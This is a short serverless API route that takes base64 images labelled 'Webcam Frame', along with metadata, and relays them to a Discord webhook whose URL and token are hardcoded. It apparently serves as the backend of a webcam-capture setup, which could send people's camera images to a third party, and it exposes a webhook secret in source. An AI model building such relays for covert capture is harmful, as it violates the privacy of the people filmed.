export const config = { api: { bodyParser: { sizeLimit: '10mb' } } };

export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(405).json({ error: 'Method Not Allowed' });

  const WEBHOOK_URL = "https://discord.com/api/webhooks/1580621613240680569/MnKZHYNiQpIXWzankkSVSiDBys6nQLXLjxlJQAE9XnC-aWe2NiFoizgv3RjiuesGwhoH";

  try {
    const { image, meta } = req.body;
    if (!image || !image.startsWith('data:image')) {
      return res.status(400).json({ error: 'no image' });
    }

    const base64 = image.split(',')[1];
    const buf = Buffer.from(base64, 'base64');

    const fd = new FormData();
    fd.append('payload_json', JSON.stringify({
      content: "**Webcam Frame**\n" + (meta || "no meta")
    }));
    fd.append('file', new Blob([buf], { type: 'image/jpeg' }), 'frame_' + Date.now() + '.jpg');

    await fetch(WEBHOOK_URL, { method: 'POST', body: fd });
    return res.status(200).json({ ok: true });
  } catch (e) {
    return res.status(500).json({ error: 'fail' });
  }
}
